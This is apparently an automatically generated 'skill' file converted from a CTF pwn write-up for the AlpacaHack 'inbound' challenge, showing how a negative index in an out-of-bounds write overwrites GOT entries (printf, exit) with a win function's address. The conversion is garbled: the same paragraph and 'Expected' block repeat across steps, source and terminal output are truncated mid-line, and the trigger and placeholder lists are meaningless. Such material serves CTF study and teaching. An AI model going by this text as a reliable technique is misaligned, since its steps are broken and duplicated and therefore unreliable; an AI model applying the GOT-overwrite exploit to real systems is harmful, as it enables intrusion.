---
id: challenge-inbound-a6dc21
name: inbound
description: 57 solves / 128 points Author: @ptr-yudai Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆
category: pwn
triggers: [inbound, mitigations, unknown]
tools: [python, pwntools, gdb, checksec, objdump, file]
artifacts: [.gz, .yml, .so]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: siunam321-ctf-writeups-d62a9c9e0ece
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# inbound

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-d62a9c9e0ece.json` (`TECH-5591EA521BDDDCFE`)
**Source validation:** `imported`

## When to use

- inbound
- mitigations
- Unknown

## Steps

### 1. Enumeration

In this challenge, we can download a file: inbound/inbound: As we can see, this inbound binary is an ELF 64-bit executable. Memory protection: RELRO: Partial RELRO, which means the GOT table can be overwritten Stack: No canary, which means we don't need to worry about leaking the canary NX: NX enabled, which means the stack is not executable PIE: No PIE, which means the base address is fixed (0x400000) Let's try to run it! In here, we can enter an index number. Let's try 1: Then, we can enter a

```bash
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound)-[2024.11.04|11:52:43(HKT)]
└> file inbound.tar.gz
inbound.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 30720
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound)-[2024.11.04|11:52:45(HKT)]
└> tar xvfz inbound.tar.gz
inbound/
inbound/inbound
inbound/Dockerfile
inbound/main.c
inbound/compose.yml
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound/inbound)-[2024.11.04|11:53:22(HKT)] └> pwn checksec ./inbound [...] Arch: amd64-64-little RELRO: Partial RELRO Stack: No canary found NX: NX enabled PIE: No PIE (0x400000) ... int slot[10]; [...] int main() { int index, value; [...] printf("index: "); scanf("%d", &index); if (index >= 10) { puts("[-] out-of-bounds"); exit(1); } printf("value: "); scanf("%d", &value); slot[index] = value; for (int i = 0; i gdb ./inbound [...] gef➤ ... gef➤

### 2. Enumeration (command 2)

In this challenge, we can download a file: inbound/inbound: As we can see, this inbound binary is an ELF 64-bit executable. Memory protection: RELRO: Partial RELRO, which means the GOT table can be overwritten Stack: No canary, which means we don't need to worry about leaking the canary NX: NX enabled, which means the stack is not executable PIE: No PIE, which means the base address is fixed (0x400000) Let's try to run it! In here, we can enter an index number. Let's try 1: Then, we can enter a

```bash
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound)-[2024.11.04|11:53:18(HKT)]
└> cd inbound
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound/inbound)-[2024.11.04|11:53:20(HKT)]
└> file inbound
inbound: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=9e9920e6eb161f0ee40de853d38ffad7488f06e7, for GNU/Linux 3.2.0, not stripped
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound/inbound)-[2024.11.04|11:53:22(HKT)] └> pwn checksec ./inbound [...] Arch: amd64-64-little RELRO: Partial RELRO Stack: No canary found NX: NX enabled PIE: No PIE (0x400000) ... int slot[10]; [...] int main() { int index, value; [...] printf("index: "); scanf("%d", &index); if (index >= 10) { puts("[-] out-of-bounds"); exit(1); } printf("value: "); scanf("%d", &value); slot[index] = value; for (int i = 0; i gdb ./inbound [...] gef➤ ... gef➤

### 3. Enumeration (command 3)

In this challenge, we can download a file: inbound/inbound: As we can see, this inbound binary is an ELF 64-bit executable. Memory protection: RELRO: Partial RELRO, which means the GOT table can be overwritten Stack: No canary, which means we don't need to worry about leaking the canary NX: NX enabled, which means the stack is not executable PIE: No PIE, which means the base address is fixed (0x400000) Let's try to run it! In here, we can enter an index number. Let's try 1: Then, we can enter a

```bash
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound/inbound)-[2024.11.04|11:54:28(HKT)]
└> ./inbound
index:
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound/inbound)-[2024.11.04|11:53:22(HKT)] └> pwn checksec ./inbound [...] Arch: amd64-64-little RELRO: Partial RELRO Stack: No canary found NX: NX enabled PIE: No PIE (0x400000) ... int slot[10]; [...] int main() { int index, value; [...] printf("index: "); scanf("%d", &index); if (index >= 10) { puts("[-] out-of-bounds"); exit(1); } printf("value: "); scanf("%d", &value); slot[index] = value; for (int i = 0; i gdb ./inbound [...] gef➤ ... gef➤

### 4. Exploitation

Hmm... Now we can leverage the out-of-bounds write vulnerable to overwrite an address's value. But where should we overwrite to? Since the binary doesn't have GOT protection (Partial RELRO), we can try to hijack a GOT function to the win function address. In the debugging session, we can enter got command to see all the GOT functions: Now you might ask: "Which GOT function should we hijack?" Because the main function only executes once, we have to hijack functions that are going to be used right

```bash
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound/inbound)-[2024.11.04|12:59:37(HKT)]
└> objdump -d inbound | grep 'win'
00000000004011d6 :
```

**Expected:** gef➤ got [...] GOT protection: Partial RelRO | GOT functions: 6 [0x404000] puts@GLIBC_2.2.5 → 0x401030 [0x404008] setbuf@GLIBC_2.2.5 → 0x7ffff7e3f2c0 [0x404010] printf@GLIBC_2.2.5 → 0x7ffff7e135b0 [0x404018] execve@GLIBC_2.2.5 → 0x401060 [0x404020] __isoc99_scanf@GLIBC_2.7 → 0x7ffff7e13150 [0x404028] exit@GLIBC_2.2.5 → 0x401080 ... int main() { [...] slot[index] = value; for (int i = 0; i python3 [...] >>> slot = 0x404060 >>> (0x404010 - slot) // 4 -20 ... gef➤ r [...] index: -20 value: 4198870 

### 5. Exploitation (command 2)

Hmm... Now we can leverage the out-of-bounds write vulnerable to overwrite an address's value. But where should we overwrite to? Since the binary doesn't have GOT protection (Partial RELRO), we can try to hijack a GOT function to the win function address. In the debugging session, we can enter got command to see all the GOT functions: Now you might ask: "Which GOT function should we hijack?" Because the main function only executes once, we have to hijack functions that are going to be used right

```bash
>>> 0x4011d6
4198870
```

**Expected:** gef➤ got [...] GOT protection: Partial RelRO | GOT functions: 6 [0x404000] puts@GLIBC_2.2.5 → 0x401030 [0x404008] setbuf@GLIBC_2.2.5 → 0x7ffff7e3f2c0 [0x404010] printf@GLIBC_2.2.5 → 0x7ffff7e135b0 [0x404018] execve@GLIBC_2.2.5 → 0x401060 [0x404020] __isoc99_scanf@GLIBC_2.7 → 0x7ffff7e13150 [0x404028] exit@GLIBC_2.2.5 → 0x401080 ... int main() { [...] slot[index] = value; for (int i = 0; i python3 [...] >>> slot = 0x404060 >>> (0x404010 - slot) // 4 -20 ... gef➤ r [...] index: -20 value: 4198870 

### 6. Exploitation (command 3)

Hmm... Now we can leverage the out-of-bounds write vulnerable to overwrite an address's value. But where should we overwrite to? Since the binary doesn't have GOT protection (Partial RELRO), we can try to hijack a GOT function to the win function address. In the debugging session, we can enter got command to see all the GOT functions: Now you might ask: "Which GOT function should we hijack?" Because the main function only executes once, we have to hijack functions that are going to be used right Documented artifact: >>> (0x404028 - slot) // 4 -14

**Expected:** gef➤ got [...] GOT protection: Partial RelRO | GOT functions: 6 [0x404000] puts@GLIBC_2.2.5 → 0x401030 [0x404008] setbuf@GLIBC_2.2.5 → 0x7ffff7e3f2c0 [0x404010] printf@GLIBC_2.2.5 → 0x7ffff7e135b0 [0x404018] execve@GLIBC_2.2.5 → 0x401060 [0x404020] __isoc99_scanf@GLIBC_2.7 → 0x7ffff7e13150 [0x404028] exit@GLIBC_2.2.5 → 0x401080 ... int main() { [...] slot[index] = value; for (int i = 0; i python3 [...] >>> slot = 0x404060 >>> (0x404010 - slot) // 4 -20 ... gef➤ r [...] index: -20 value: 4198870 

## Placeholders to review

`HKT`, `LSB`, `SYSV`, `GNU`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
